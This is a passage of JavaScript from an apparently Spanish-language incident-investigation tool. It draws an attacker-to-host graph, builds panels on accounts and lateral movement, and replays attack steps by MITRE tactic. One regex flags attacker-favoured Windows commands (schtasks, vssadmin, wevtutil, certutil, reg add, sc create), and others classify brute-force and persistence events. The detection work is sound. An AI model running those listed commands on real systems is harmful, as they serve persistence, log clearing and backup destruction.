    const A = g.nodes[x.a], B = g.nodes[x.b]; if (!A || !B) return;
    const p = sbPath(A, B, x.kind), on = sbHi(x);
    const col = x.sev ? COL[x.sev] : x.kind === 'lat' ? '#f97316' : x.fail ? '#f43f5e' : '#22d3ee';
    s += `<path d="${p.d}" fill="none" stroke="transparent" stroke-width="12" data-edge="${esc(x.k)}" data-style="cursor:pointer" pointer-events="stroke"><title>${esc(A.label)} → ${esc(B.label)} · ${x.ids.length} evento(s)</title></path>`;
    const op = on ? (focus ? 0.95 : 0.42) : (focus ? 0.04 : 0.10);
    s += `<path d="${p.d}" fill="none" stroke="${col}" stroke-width="${Math.min(2.8, 1 + x.ids.length / 7)}" stroke-opacity="${op}" ${x.kind === 'lat' ? 'stroke-dasharray="6 4"' : ''} ${play && on ? 'class="sb-play-edge"' : ''} marker-end="url(#arrS)" pointer-events="none"/>`;
    if (on && showLbl) {
      const top = Object.entries(x.types).sort((a, b) => b[1] - a[1])[0][0];
      const label = `${top} ×${x.ids.length}`, w = Math.min(180, 12 + label.length * 5.2);
      s += `<g pointer-events="none"><rect x="${p.mx - w / 2}" y="${p.my - 8}" width="${w}" height="16" rx="8" fill="#0b1020" stroke="${col}"/><text x="${p.mx}" y="${p.my + 3}" text-anchor="middle" font-size="8" fill="#e2e8f0">${esc(label)}</text></g>`;
    }
    if (on && showOrder && orden[x.k]) s += `<g pointer-events="none"><circle cx="${p.mx}" cy="${p.my - 16}" r="8" fill="#22d3ee"/><text x="${p.mx}" y="${p.my - 13}" text-anchor="middle" font-size="8" font-weight="800" fill="#0b1020">${orden[x.k]}</text></g>`;
  });
  nodes.forEach((n) => {
    const kind = nodeKind(n), c = nodeColor(n);
    const isSel = SB.sel === n.key, mk = marks.includes(n.key);
    const isCenter = g.center && g.center.key === n.key;
    const dim = play && !(SB.playNodes && SB.playNodes.has(n.key));
    const label = shortTxt(n.label, 25);
    const boxW = Math.min(180, Math.max(96, label.length * 6.4 + 18));
    const R = isCenter ? 34 : 26;
    s += `<g data-node="${esc(n.key)}" data-style="cursor:pointer" tabindex="0" role="button" aria-label="${esc(nodeSub(n))} ${esc(n.label)}" opacity="${dim ? 0.22 : 1}">
      ${isCenter ? `<circle cx="${n.x}" cy="${n.y}" r="43" fill="none" stroke="${c}" stroke-opacity=".38" stroke-width="1.5" filter="url(#sbFxGlow)"/><text x="${n.x}" y="${n.y - 49}" text-anchor="middle" font-size="9" font-weight="900" fill="${c}" letter-spacing="1">${n.ext ? 'ATACANTE EXTERNO' : 'ATACANTE'}</text>` : ''}
      <rect x="${n.x - R}" y="${n.y - R}" width="${R * 2}" height="${R * 2}" rx="15" fill="#0b1222" stroke="${isSel ? '#ffffff' : c}" stroke-width="${isSel ? 3.5 : (isCenter ? 3 : 2.2)}"><title>${esc(n.label)} · ${nodeSub(n)} · ${n.evs.length} evento(s)</title></rect>
      ${iconMarkup(kind, c, n.x, n.y)}
      ${mk ? `<rect x="${n.x - R - 5}" y="${n.y - R - 5}" width="${R * 2 + 10}" height="${R * 2 + 10}" rx="18" fill="none" stroke="#facc15" stroke-width="2" pointer-events="none"/>` : ''}
      <rect x="${n.x - boxW / 2}" y="${n.y + R + 3}" width="${boxW}" height="30" rx="6" fill="#060b15" fill-opacity=".88" pointer-events="none"/>
      <text x="${n.x}" y="${n.y + R + 15}" text-anchor="middle" font-size="10.5" font-weight="700" fill="#e2e8f0" pointer-events="none">${esc(label)}</text>
      <text x="${n.x}" y="${n.y + R + 28}" text-anchor="middle" font-size="8.5" fill="#94a3b8" pointer-events="none">${nodeSub(n)} · ${n.evs.length} ev.</text>
      ${mk ? `<text x="${n.x + R}" y="${n.y - R + 2}" font-size="11" pointer-events="none">🔎</text>` : ''}
    </g>`;
  });
  s += `<g id="sbFx" pointer-events="none"></g></g></svg>`;
  box.innerHTML = s;
  if (SB.play && SB.play.i >= 0) {
    sbSetupTraveler();
    sbAnimateTraveler(SB.play.animT || 0);
  }
}

/* ---------- paneles ---------- */
function bloquePrimerContacto() {
  const g = SB.g, ev = g.events;
  if (!ev.length) return '<span class="muted">Sin eventos con fecha para este incidente.</span>';
  const p = ev[0], h = hostOf(p), ext = p.ip && !isPrivate(p.ip);
  return ext
    ? `<b>Primer contacto desde el exterior:</b> ${fmt(p.ts)} desde ${esc(p.ip)} hacia ${esc(h || '—')}${p.user ? ` con la cuenta ${esc(p.user)}` : ''}.`
    : `<b>Primer evento:</b> ${fmt(p.ts)} ${p.ip ? `desde ${esc(p.ip)}` : ''}${h ? ` hacia ${esc(h)}` : ''}.`;
}
function bloqueArista(x) {
  const g = SB.g, A = g.nodes[x.a], B = g.nodes[x.b];
  if (!A || !B) return '';
  const ts = x.ids.map((id) => EVT[id].ts);
  const tipos = {};
  x.ids.forEach((id) => { const t = tipoCorto(EVT[id]); tipos[t] = (tipos[t] || 0) + 1; });
  return `<div class="dec"><b>Conexión: ${esc(A.label)} → ${esc(B.label)}</b><br>${x.ids.length} evento(s) · Lapso: ${fmt(new Date(arrMin(ts)))} → ${fmt(new Date(arrMax(ts)))}
    <table data-style="margin-top:8px"><thead><tr><th>Tipo de conexión</th><th>Eventos</th></tr></thead><tbody>
    ${Object.entries(tipos).map(([t, n]) => `<tr><td>${esc(t)}</td><td>${n}</td></tr>`).join('')}</tbody></table></div>
    <button class="ghost sm" type="button" data-clearsel="1">Quitar selección</button>`;
}
function bloqueEvento() {
  const g = SB.g, e = EVT[SB.evt];
  if (!e) return '';
  const W5 = 5 * 60000;
  const win = g.events.filter((x) => Math.abs(x.ts - e.ts) <= W5);
  const grp = {};
  win.forEach((x) => { const k = tipoCorto(x) + ' ||| ' + (x.ip || '—') + ' → ' + (hostOf(x) || '—'); (grp[k] = grp[k] || []).push(x); });
  return `<div class="dec"><b>Evento seleccionado</b> · Lapso: ${fmt(new Date(+e.ts - W5))} → ${fmt(new Date(+e.ts + W5))} (±5 min) · ${win.length} evento(s)
    <button class="ghost sm" type="button" data-clearsel="1" data-style="margin-left:8px">Quitar selección</button>
    <div class="table-wrap" data-style="margin-top:8px"><table><thead><tr><th>Tipo</th><th>Origen → destino</th><th>Eventos</th><th>Primero</th><th>Último</th></tr></thead><tbody>
    ${Object.entries(grp).map(([k, arr]) => { const [tp, ruta] = k.split(' ||| '); return `<tr><td>${esc(tp)}</td><td>${esc(ruta)}</td><td>${arr.length}</td><td>${fmt(arr[0].ts)}</td><td>${fmt(arr[arr.length - 1].ts)}</td></tr>`; }).join('')}
    </tbody></table></div></div>`;
}
function bloqueNodo(n) {
  const g = SB.g;
  if (!n) return '';
  const tipoTxt = n.type === 'ip' ? (n.ext ? 'Origen externo' : 'Origen interno') : n.type === 'user' ? 'Cuenta' : (n.kind === 'server' ? 'Servidor destino' : 'Estación destino');
  const movs = n.evs.map((id) => EVT[id]).filter(Boolean).sort((a, b) => a.ts - b.ts);
  const conex = Object.values(g.edges).filter((x) => x.a === n.key || x.b === n.key);
  const rels = Object.values(g.rel).filter((r) => r.a === n.key || r.b === n.key);
  const marcado = sbMarks().includes(n.key);
  const noteKey = SB.incKey + '|' + n.key;
  const allSteps = attackStepsFor(null);
  ATTACK_STEPS = allSteps;
  const cmds = allSteps.filter((s) => s.process && (s.users.includes(n.label) || s.hosts.includes(n.label) || s.origins.includes(n.label)));
  const summary = `<h3 data-style="margin-top:0">${esc(n.label)}</h3>
    <p class="muted">${tipoTxt} · ${n.evs.length} evento(s) · ${movs.length ? `${fmt(movs[0].ts)} → ${fmt(movs[movs.length - 1].ts)}` : ''}</p>
    <div class="row" data-style="gap:6px;margin-bottom:8px;justify-content:flex-start">
      <button class="btn sm" type="button" data-mark="${esc(n.key)}">${marcado ? 'Quitar de investigar' : '🔎 Marcar para investigar'}</button>
      <button class="ghost sm" type="button" data-listfilter="${esc(n.key)}">Ver solo sus eventos</button>
    </div>
    <h4>Relaciones con otras entidades</h4>
    ${conex.length ? conex.map((x) => { const other = g.nodes[x.a === n.key ? x.b : x.a]; return `<div class="muted" data-style="font-size:12px">· ${esc(other ? other.label : '—')} (${x.kind === 'lat' ? 'movimiento lateral' : 'conexión'}) · ${x.ids.length} evento(s)</div>`; }).join('') : '<span class="muted">Sin conexiones</span>'}
    ${rels.length ? `<h4>Atacantes relacionados</h4>${rels.map((r) => { const other = g.nodes[r.a === n.key ? r.b : r.a]; return `<div data-style="font-size:12px;color:#c4b5fd">· ${esc(other ? other.label : '—')}: comparte ${esc(r.comp.join(', '))}</div>`; }).join('')}` : ''}
    <h4>Recorrido de movimientos</h4>
    <div data-style="max-height:260px;overflow:auto">${movs.slice(0, 120).map((e, i) => `<div data-style="font-size:12px;padding:3px 0;border-bottom:1px solid ${VIZ.line}"><b>${i + 1}.</b> ${fmt(e.ts)} · ${esc(e.user || '—')} · ${esc(e.ip || '')} → ${esc(hostOf(e) || '—')} · <span class="muted">${esc(tipoCorto(e))}</span></div>`).join('')}</div>
    <h4>Notas del analista</h4>
    <textarea id="sbNote" data-key="${esc(n.key)}" rows="3" data-style="width:100%" placeholder="Qué validar en este nodo…">${esc((NOTES.sb || {})[noteKey] || '')}</textarea>`;
  const cmdHtml = cmds.length
    ? `<div class="attack-mini" data-style="margin-top:8px">${cmds.map((s) => `<button class="attack-step" type="button" data-attack-step="${s.n}"><span class="n">${s.n}</span><small>${s.t0 ? fmt(s.t0) : 's/f'} · ${esc(s.plain || '')}</small><b>${esc(shortTxt(s.process || s.title, 56))}</b><em>${esc(s.account || '—')} → ${esc(s.dest || '—')}</em></button>`).join('')}</div>`
    : '<p class="muted" data-style="margin-top:10px">No se encontraron comandos ejecutados asociados a este activo.</p>';
  return `<div class="sb-tabs"><button class="on" type="button" data-sb-tab="resumen">Resumen</button><button type="button" data-sb-tab="comandos">⚙️ Comandos ejecutados <span class="badge">${cmds.length}</span></button></div>
    <div data-sb-panel="resumen">${summary}</div>
    <div data-sb-panel="comandos" hidden><p class="muted" data-style="margin:4px 0 0">Comandos y procesos ejecutados por este activo en todos los incidentes recolectados.</p>${cmdHtml}</div>`;
}
function bloqueResumenIncidente() {
  const g = SB.g;
  const ext = Object.values(g.nodes).filter((n) => n.type === 'ip' && n.ext);
  const rels = Object.values(g.rel);
  const inc = INCIDENTS.find((i) => i.id === SB.inc);
  const om = g.omitted || {};
  return `<h3 data-style="margin-top:0">Resumen del sandbox</h3>
    <p class="muted">${inc ? `${esc(inc.id)} · ${fmtN(inc.eventCount)} eventos · riesgo ${fmtN(inc.risk)}/100` : ''}</p>
    <p class="muted">${ext.length} origen(es) externo(s), ${Object.values(g.nodes).filter((n) => n.type === 'user').length} cuenta(s), ${Object.values(g.nodes).filter((n) => n.type === 'host').length} equipo(s) destino.</p>
    ${bloquePrimerContacto()}
    <p class="muted small">Se muestran hasta ${SB_LIMIT.origins} orígenes, ${SB_LIMIT.users} cuentas y ${SB_LIMIT.hosts} destinos para mantener los nombres legibles${(om.origins || om.users || om.hosts) ? ` (${[om.origins ? om.origins + ' origen(es)' : '', om.users ? om.users + ' cuenta(s)' : '', om.hosts ? om.hosts + ' destino(s)' : ''].filter(Boolean).join(', ')} adicionales)` : ''}.</p>
    <h4>Atacantes relacionados</h4>
    ${rels.length ? rels.map((r) => `<div data-style="font-size:12px;color:#c4b5fd">· ${esc((g.nodes[r.a] || {}).label || r.a)} y ${esc((g.nodes[r.b] || {}).label || r.b)} comparten ${esc(r.comp.join(', '))}</div>`).join('') : '<span class="muted">No se detectaron orígenes externos que compartan cuentas o equipos.</span>'}
    <p class="muted" data-style="margin-top:10px">Haz clic en un nodo para ver sus movimientos, o en una conexión para ver sus eventos. Usa «Reproducir secuencia» para ver el ataque paso a paso.</p>`;
}
function bloquePendientes() {
  const g = SB.g, m = sbMarks().filter((k) => g.nodes[k]);
  return `<h4 data-style="margin-top:14px">Pendientes por investigar (${m.length})</h4>
    ${m.length ? m.map((k) => `<div data-style="font-size:12px;padding:3px 0"><span data-node="${esc(k)}" data-style="cursor:pointer;color:#facc15">🔎 ${esc(g.nodes[k].label)}</span></div>`).join('') : '<span class="muted">Marca nodos con 🔎 para llevar una lista de lo que vas a investigar.</span>'}`;
}
function renderSbInfo() {
  const el = $('sbInfo'); if (!el || !SB.g) return;
  let h;
  if (SB.evt !== null) h = bloqueEvento();
  else if (SB.edge) h = bloqueArista(SB.g.edges[SB.edge]);
  else if (SB.sel) h = bloqueNodo(SB.g.nodes[SB.sel]);
  else h = bloqueResumenIncidente();
  el.innerHTML = `<div data-style="padding:4px 2px">${h}</div>${bloquePendientes()}`;
}
function renderSbList() {
  const wrap = $('sbListWrap'), list = $('sbList'); if (!wrap || !list || !SB.g) return;
  const keep = wrap.scrollTop;
  const ids = SB.listFilter && SB.g.nodes[SB.listFilter] ? SB.g.nodes[SB.listFilter].evs : SB.g.events.map((e) => e.id);
  list.innerHTML = ids.slice(0, 300).map((id) => {
    const e = EVT[id], sel = SB.evt === id, sv = (FLAG[id] || {}).sev;
    return `<div data-ev="${id}" data-style="cursor:pointer;border-left:4px solid ${sv ? COL[sv] : '#475569'};background:${sel ? '#22d3ee33' : '#ffffff06'};border-radius:8px;padding:6px 8px;margin-bottom:6px">
      <small class="muted">${fmt(e.ts)}</small>
      <div data-style="font-size:12px"><b>${esc(e.user || '—')}</b> ${esc(e.ip || '')} → ${esc(hostOf(e) || '—')}</div>
      <div class="muted" data-style="font-size:11px">${esc(tipoCorto(e))} · ${esc(shortTxt(e.detail, 50))}</div></div>`;
  }).join('') || '<span class="muted">Sin eventos.</span>';
  $('sbListHdr').innerHTML = SB.listFilter && SB.g.nodes[SB.listFilter] ? `· filtrado por <b>${esc(SB.g.nodes[SB.listFilter].label)}</b> <button class="ghost sm" type="button" data-clearlist="1">✕</button>` : '';
  wrap.scrollTop = keep;
}

/* ---------- reproducción de la secuencia ---------- */
function sbTravelFor(events, originOverride) {
  const first = events[0], last = events[events.length - 1];
  const origin = originOverride || (first && first.ip);
  const account = (last && last.user) || (first && first.user) || '';
  const dest = (last && hostOf(last)) || (first && hostOf(first)) || '';
  const segments = [];
  if (origin && account) segments.push({ a: 'I' + origin, b: 'U' + account, kind: isPrivate(origin) ? 'int' : 'ext' });
  if (account && dest) segments.push({ a: 'U' + account, b: 'H' + dest, kind: 'edge' });
  if (!segments.length && origin && dest) segments.push({ a: 'I' + origin, b: 'H' + dest, kind: 'edge' });
  return { segments, route: [origin, account, dest].filter(Boolean).join(' → ') };
}
function sbStepEvents(f) {
  return (f && f.evidence && f.evidence.length ? f.evidence : (f ? f.ids.map((id) => EVT[id]) : [])).filter(Boolean).slice().sort((a, b) => a.ts - b.ts);
}
function sbAttackStepFrom(f, e, opts = {}) {
  e = e || {};
  const tactic = (f && f.tactic) || 'Other';
  const users = uniq([...(f ? f.users : []), e.user, opts.account].filter(Boolean));
  const origins = uniq([...(f ? f.ips : []), e.ip, opts.origin].filter(Boolean));
  const hosts = uniq([...(f ? f.hosts : []), hostOf(e), opts.host].filter(Boolean));
  const origin = opts.origin || e.ip || (f && f.ips[0]) || '';
  const account = opts.account || e.user || (f && f.users[0]) || '';
  const dest = opts.host || hostOf(e) || (f && f.hosts[0]) || '';
  const travel = sbTravelFor([{ ip: origin, user: account, dest, host: dest, ts: e.ts }]);
  const lateral = !!opts.lateral || tactic === 'Lateral Movement';
  const sev = (f && f.sev) || (FLAG[e.id] && FLAG[e.id].sev) || 'Bajo';
  const process = String(e.proc || e.action || (lateral ? 'Inicio de sesión remoto / SMB' : (f ? f.title : 'Evento'))).trim();
  let title = f ? f.title : (e.detail || e.action || 'Evento');
  if (lateral) title = `Movimiento lateral: ${account || '—'} → ${dest || '—'}`;
  let change = '';
  if (lateral) change = '';
  else if (tactic === 'Impact') change = f ? f.title : 'Impacto';
  else if (tactic === 'Privilege Escalation') change = `Cambio de privilegios: ${account || '—'} en ${dest || '—'}`;
  else if (f && /cuenta/i.test(f.cat)) change = `Cambio de cuenta: ${f.title}`;
  else if (e.proc && /(net\s+(user|localgroup)|schtasks|vssadmin|wevtutil|powershell|certutil|reg\s+add|sc\s+create)/i.test(e.proc)) change = `Proceso ejecutado: ${shortTxt(e.proc, 90)}`;
  const compromised = !!(lateral || (e.isOk && e.isLogon) || tactic === 'Privilege Escalation' || tactic === 'Impact');
  return {
    incId: opts.incId || '',
    ids: e.id ? [e.id] : (f ? f.ids.slice(0, 3) : []),
    nodes: travel.segments.flatMap((s) => [s.a, s.b]),
    users, origins, hosts, origin, account, dest, travel,
    cat: f ? f.cat : '',
    tactic, plain: tacPlain(tactic), sev,
    mitre: f ? f.mitre.slice() : [],
    title, process, action: e.action || '', desc: f ? f.desc : (e.detail || ''),
    change, compromised, lateral,
    t0: e.ts || (f && f.t0) || null, t1: e.ts || (f && f.t1) || null,
    evidence: e.id ? [e] : (f ? f.evidence.slice(0, 3) : []),
    short: lateral ? `Lateral ${account || '—'}→${dest || '—'}` : (f ? f.title : (e.action || 'Evento'))
  };
}
function attackStepsFor(inc) {
  const list = inc ? [inc] : INCIDENTS;
  const out = [];
  const seen = new Set();
  const push = (f, e, opts = {}) => {
    const st = sbAttackStepFrom(f, e, { ...opts, incId: inc ? inc.id : '' });
    const key = `${f ? f.id : 'x'}|${st.account}|${st.dest}|${st.process}|${Math.floor((+st.t0 || 0) / 60000)}`;
    if (seen.has(key)) return;
    seen.add(key); out.push(st);
  };
  list.forEach((cur) => {
    const covered = new Set();
    cur.findings.forEach((f) => {
      const evs = sbStepEvents(f);
      const ev = evs[0] || {};
      (f.ids || []).forEach((id) => covered.add(id));
      if (f.tactic === 'Lateral Movement') {
        const hs = uniq(f.hosts || []);
        if (hs.length) hs.forEach((h) => push(f, ev, { host: h, lateral: true, account: (f.users || [])[0] || ev.user }));
        else push(f, ev, { lateral: true });
      } else if (f.cat === 'Comandos y procesos') {
        const pe = evs.filter((e) => e.proc || e.action).slice(0, 8);
        (pe.length ? pe : [ev]).forEach((e) => push(f, e));
      } else if (f.tactic === 'Privilege Escalation' || f.tactic === 'Impact' || /cuenta/i.test(f.cat)) {
        evs.slice(0, 3).forEach((e) => push(f, e));
      } else {
        push(f, ev);
      }
    });
    cur.events.forEach((e) => {
      if (!e.proc || covered.has(e.id)) return;
      if (!/proceso|process|4688|powershell|cmd|service|servicio/i.test(`${e.action} ${e.detail}`)) return;
      const f = cur.findings.find((x) => x.ids.includes(e.id));
      push(f, e);
    });
    if (cur.events.length) {
      const lastEv = cur.events.reduce((a, b) => (a.ts >= b.ts ? a : b));
      const before = out.length;
      const f = cur.findings.find((x) => x.ids.includes(lastEv.id));
      push(f, lastEv);
      if (out.length > before) {
        const st = out[out.length - 1];
        st.title = `Última actividad observada: ${lastEv.action || lastEv.detail || 'evento'}`;
        st.short = 'Última actividad';
      }
    }
  });
  out.sort((a, b) => (+a.t0 || 0) - (+b.t0 || 0));
  out.forEach((s, i) => { s.n = i + 1; });
  return out.slice(0, 80);
}
function sbPlayStepFromFindings(fs, mode) {
  const ids = uniq(fs.flatMap((f) => f.ids));
  const idSet = new Set(ids);
  const events = ids.map((id) => EVT[id]).filter(Boolean).sort((a, b) => a.ts - b.ts);
  const nodes = uniq(events.flatMap((e) => [e.ip ? 'I' + e.ip : null, e.user ? 'U' + e.user : null, hostOf(e) ? 'H' + hostOf(e) : null]).filter(Boolean));
  const edges = Object.values(SB.g.edges).filter((x) => x.ids.some((id) => idSet.has(id))).map((x) => x.k);
  const tactic = fs[0].tactic || 'Other';
  const plain = tacPlain(tactic);
  const sev = fs.reduce((m, f) => SEV[f.sev] > SEV[m] ? f.sev : m, 'Bajo');
  const t0 = arrMin(fs.map((f) => +f.t0).filter((n) => isFinite(n)));
  const t1 = arrMax(fs.map((f) => +f.t1).filter((n) => isFinite(n)));
  const travel = sbTravelFor(events, SB.incOrigin);
  const baseDesc = mode === 'finding' ? fs[0].desc : fs.slice(0, 4).map((f) => f.title).join(' · ') + (fs.length > 4 ? ` · +${fs.length - 4} más` : '');
  return {
    ids, nodes, edges, tactic, plain, sev, travel, t0: isFinite(t0) ? new Date(t0) : null, t1: isFinite(t1) ? new Date(t1) : null,
    mitre: uniq(fs.flatMap((f) => f.mitre)),
    title: mode === 'finding' ? fs[0].title : `${plain} (${fs.length} hallazgo${fs.length === 1 ? '' : 's'})`,
    desc: baseDesc + (travel.route ? ` · Ruta: ${travel.route}` : ''),
    count: fs.length
  };
}
function sbPlayStepFromEvent(e) {
  const fs = INCIDENTS.find((i) => i.id === SB.inc)?.findings.filter((f) => f.ids.includes(e.id)) || [];
  const tactic = fs.length ? fs.reduce((m, f) => (TAC_ORDER[f.tactic] ?? 99) < (TAC_ORDER[m] ?? 99) ? f.tactic : m, fs[0].tactic) : 'Other';
  const sev = (FLAG[e.id] && FLAG[e.id].sev) || fs.reduce((m, f) => SEV[f.sev] > SEV[m] ? f.sev : m, 'Bajo');
  const t = e.aprox ? null : e.ts;
  const travel = sbTravelFor([e]);
  return {
    ids: [e.id], nodes: [e.ip ? 'I' + e.ip : null, e.user ? 'U' + e.user : null, hostOf(e) ? 'H' + hostOf(e) : null].filter(Boolean),
    edges: Object.values(SB.g.edges).filter((x) => x.ids.includes(e.id)).map((x) => x.k),
    tactic, plain: tacPlain(tactic), sev, travel, t0: t, t1: t,
    mitre: uniq(fs.flatMap((f) => f.mitre)),
    title: `${e.user || '—'} ${e.ip ? e.ip + ' ' : ''}→ ${hostOf(e) || '—'}`,
    desc: `${tipoCorto(e)} · ${e.detail || 'sin detalle'}${travel.route ? ` · Ruta: ${travel.route}` : ''}`,
    count: 1
  };
}
function sbBuildPlaySteps() {
  if (!SB.play) return;
  const inc = INCIDENTS.find((i) => i.id === SB.inc);
  if (!inc || !SB.g) { SB.play.steps = []; return; }
  const ext = inc.events.filter((e) => e.ip && !isPrivate(e.ip)).sort((a, b) => a.ts - b.ts)[0];
  SB.incOrigin = ext ? ext.ip : '';
  if (SB.play.mode === 'timeline') {
    const all = attackStepsFor(inc);
    SB.play.steps = mTac ? all.filter((s) => s.tactic === mTac) : all;
    return;
  }
  if (SB.play.mode === 'event') {
    const tacOf = new Map();
    inc.findings.forEach((f) => f.ids.forEach((id) => {
      const v = TAC_ORDER[f.tactic] ?? 99;
      if (!tacOf.has(id) || v < tacOf.get(id)) tacOf.set(id, v);
    }));
    const list = inc.events.slice().sort((a, b) => (tacOf.get(a.id) ?? 99) - (tacOf.get(b.id) ?? 99) || a.ts - b.ts);
    SB.play.steps = list.map(sbPlayStepFromEvent);
    return;
  }
  const findings = inc.findings.slice().sort((a, b) => (TAC_ORDER[a.tactic] ?? 99) - (TAC_ORDER[b.tactic] ?? 99) || (+a.t0 || 0) - (+b.t0 || 0));
  if (SB.play.mode === 'finding') {
    SB.play.steps = findings.map((f) => sbPlayStepFromFindings([f], 'finding')).slice(0, 30);
  } else {
    const groups = new Map();
    findings.forEach((f) => { const k = f.tactic || 'Other'; if (!groups.has(k)) groups.set(k, []); groups.get(k).push(f); });
    SB.play.steps = [...groups.values()].map((fs) => sbPlayStepFromFindings(fs, 'tactic')).slice(0, 20);
  }
}
function sbPrimaryEdge(st) {
  const list = (st.edges || []).map((k) => SB.g.edges[k]).filter((x) => x && SB.g.vis.has(x.a) && SB.g.vis.has(x.b));
  const rank = (x) => (x.a[0] === 'I' && x.b[0] === 'U') ? 0 : (x.a[0] === 'U' && x.b[0] === 'H') ? 1 : (x.a[0] === 'I' && x.b[0] === 'H') ? 2 : x.kind === 'lat' ? 3 : 4;
  return list.sort((a, b) => rank(a) - rank(b))[0] || null;
}
function sbWhatHappened(st) {
  if (!st) return 'Evento';
  if (st.change) return shortTxt(st.change, 54);
  const t = `${st.title || ''} ${st.action || ''} ${st.process || ''} ${st.desc || ''}`.toLowerCase();
  if (/failed to log on|fallo.*sesi|failed.*log|logon failure/.test(t)) return 'Intento fallido de inicio de sesión';
  if (/successfully logged on|exitoso.*sesi|success.*log/.test(t)) return 'Inicio de sesión exitoso';
  if (/privilege|privilegio/.test(t)) return 'Cambio de privilegios';
  if (/lateral/.test(t)) return 'Movimiento lateral';
  if (/persist|scheduled|run key|tarea programada/.test(t)) return 'Posible persistencia';
  if (/backup|shadow|delete|eliminaci/.test(t)) return 'Acción de impacto';
  if (/credential|password|spray|brute|fuerza/.test(t)) return 'Intento de robo de credenciales';
  if (/service|servicio/.test(t)) return 'Cambio en servicio';
  if (/account|cuenta/.test(t)) return 'Cambio de cuenta';
  return shortTxt(st.process || st.title || 'Evento', 54);
}
function sbSetupTraveler() {
  const p = SB.play;
  if (!p || p.i < 0) return;
  const fx = $('sbFx'); if (!fx) return;
  const st = p.steps[p.i];
  let segs = (st.travel && st.travel.segments ? st.travel.segments : []).filter((s) => SB.g.vis.has(s.a) && SB.g.vis.has(s.b) && SB.g.nodes[s.a] && SB.g.nodes[s.b]);
  if (!segs.length) {
    const e = sbPrimaryEdge(st);
    if (e) segs = [{ a: e.a, b: e.b, kind: e.kind }];
  }
  if (!segs.length) { fx.innerHTML = ''; SB.fx = null; return; }
  const hist = (SB.playHistory || []).filter((s) => SB.g.vis.has(s.a) && SB.g.vis.has(s.b) && SB.g.nodes[s.a] && SB.g.nodes[s.b]).map((s) => {
    const A = SB.g.nodes[s.a], B = SB.g.nodes[s.b];
    return { A, B, d: sbPath(A, B, s.kind).d };
  });
  const histHtml = hist.map((s) => `<path class="sbFxHist" d="${s.d}" fill="none" stroke="#f59e0b" stroke-width="2" stroke-linecap="round" stroke-opacity=".28" stroke-dasharray="4 4"/>`).join('');
  let netHtml = '';
  const centerNode = SB.g.center;
  if (centerNode && segs[0] && segs[0].a !== centerNode.key) {
    const A = SB.g.nodes[centerNode.key], B = SB.g.nodes[segs[0].a];
    if (A && B) {
      const p = sbPath(A, B, 'edge');
      netHtml = `<path class="sbFxNet" d="${p.d}" fill="none" stroke="#38bdf8" stroke-width="1.5" stroke-opacity=".22" stroke-dasharray="2 6"/>`
        + `<text x="${p.mx}" y="${p.my - 6}" text-anchor="middle" font-size="8" fill="#38bdf8" opacity=".65" letter-spacing="1">${centerNode.ext ? 'RED EXTERNA' : 'ORIGEN'}</text>`;
    }
  }
  const defs = segs.map((s) => {
    const A = SB.g.nodes[s.a], B = SB.g.nodes[s.b];
    return { A, B, d: sbPath(A, B, s.kind).d };
  });
  fx.innerHTML = netHtml + histHtml + defs.map((s, i) => `<path class="sbFxTrail" data-fx="${i}" d="${s.d}" fill="none" stroke="#e0f2fe" stroke-width="4" stroke-linecap="round" stroke-opacity=".95" filter="url(#sbFxGlow)"/>`).join('')
    + `<circle id="sbFxDot" cx="${defs[0].A.x}" cy="${defs[0].A.y}" r="6" fill="#ffffff" stroke="#22d3ee" stroke-width="2" filter="url(#sbFxGlow)"/>`
    + `<g id="sbFxTip" opacity="0" pointer-events="none"><rect id="sbFxTipBg" rx="7" fill="#0b1220" stroke="#22d3ee" stroke-width="1.2" filter="url(#sbFxGlow)"/><text id="sbFxTipTx" fill="#e2e8f0" font-size="10" font-weight="800"></text><text id="sbFxTipSub" fill="#94a3b8" font-size="8.5"></text></g>`;
  const paths = [...fx.querySelectorAll('.sbFxTrail')];
  let cum = 0;
  const arr = paths.map((path) => {
    const len = typeof path.getTotalLength === 'function' ? path.getTotalLength() : 100;
    const obj = { path, len, cum };
    cum += len;
    return obj;
  });
  SB.fx = { segs: arr, total: cum, dot: $('sbFxDot') };
}
function sbAnimateTraveler(t) {
  const p = SB.play, fx = SB.fx;
  if (!p || !fx || !fx.dot || !fx.segs.length) return;
  try {
    const tt = clamp(t, 0, 1);
    const target = fx.total * tt;
    let point = null;
    fx.segs.forEach((s) => {
      const start = s.cum, end = s.cum + s.len;
      const local = clamp((target - start) / Math.max(1, s.len), 0, 1);
      s.path.style.strokeDasharray = s.len;
      s.path.style.strokeDashoffset = s.len * (1 - local);
      if (!point && target >= start && target <= end) point = s.path.getPointAtLength(s.len * local);
    });
    if (!point) {
      const last = fx.segs[fx.segs.length - 1];
      point = last.path.getPointAtLength(last.len);
    }
    fx.dot.setAttribute('cx', point.x);
    fx.dot.setAttribute('cy', point.y);
    const tip = $('sbFxTip'), bg = $('sbFxTipBg'), tx = $('sbFxTipTx'), sub = $('sbFxTipSub');
    if (tip && bg && tx && sub) {
      if (tt >= 0.45) {
        const st = p.steps[p.i];
        const label = sbWhatHappened(st);
        const subline = [st.account, st.dest].filter(Boolean).join(' → ');
        const w = Math.min(280, Math.max(150, label.length * 6.4 + 22));
        const h = subline ? 42 : 28;
        let x = point.x + 16, y = point.y - h - 14;
        if (x + w > SB_W - 12) x = point.x - w - 12;
        if (x < 12) x = 12;
        if (y < 12) y = point.y + 16;
        bg.setAttribute('x', x); bg.setAttribute('y', y); bg.setAttribute('width', w); bg.setAttribute('height', h);
        tx.setAttribute('x', x + 9); tx.setAttribute('y', y + 16); tx.textContent = label;
        sub.setAttribute('x', x + 9); sub.setAttribute('y', y + 31); sub.textContent = subline;
        tip.setAttribute('opacity', '1');
      } else {
        tip.setAttribute('opacity', '0');
      }
    }
    if (p.playing && $('sbStepLbl')) $('sbStepLbl').textContent = `Paso ${p.i + 1} de ${p.steps.length} · ${Math.round(tt * 100)}%`;
  } catch (_) {}
}
function sbEventTick(now) {
  const p = SB.play;
  if (!p || !p.playing) return;
  const dur = p.mode === 'timeline' ? Math.max(1000, 2200 / p.speed) : p.mode === 'event' ? Math.max(400, 1600 / p.speed) : Math.max(1200, 2800 / p.speed);
  if (!p.stepAt) p.stepAt = now - (p.animT || 0) * dur;
  const t = clamp((now - p.stepAt) / dur, 0, 1);
  p.animT = t;
  sbAnimateTraveler(t);
  if (t >= 1) {
    if (p.i >= p.steps.length - 1) {
      p.playing = false; p.raf = null; sbRenderPlay(); return;
    }
    p.stepAt = now; p.animT = 0;
    sbSetPlayStep(p.i + 1);
    p.stepAt = now;
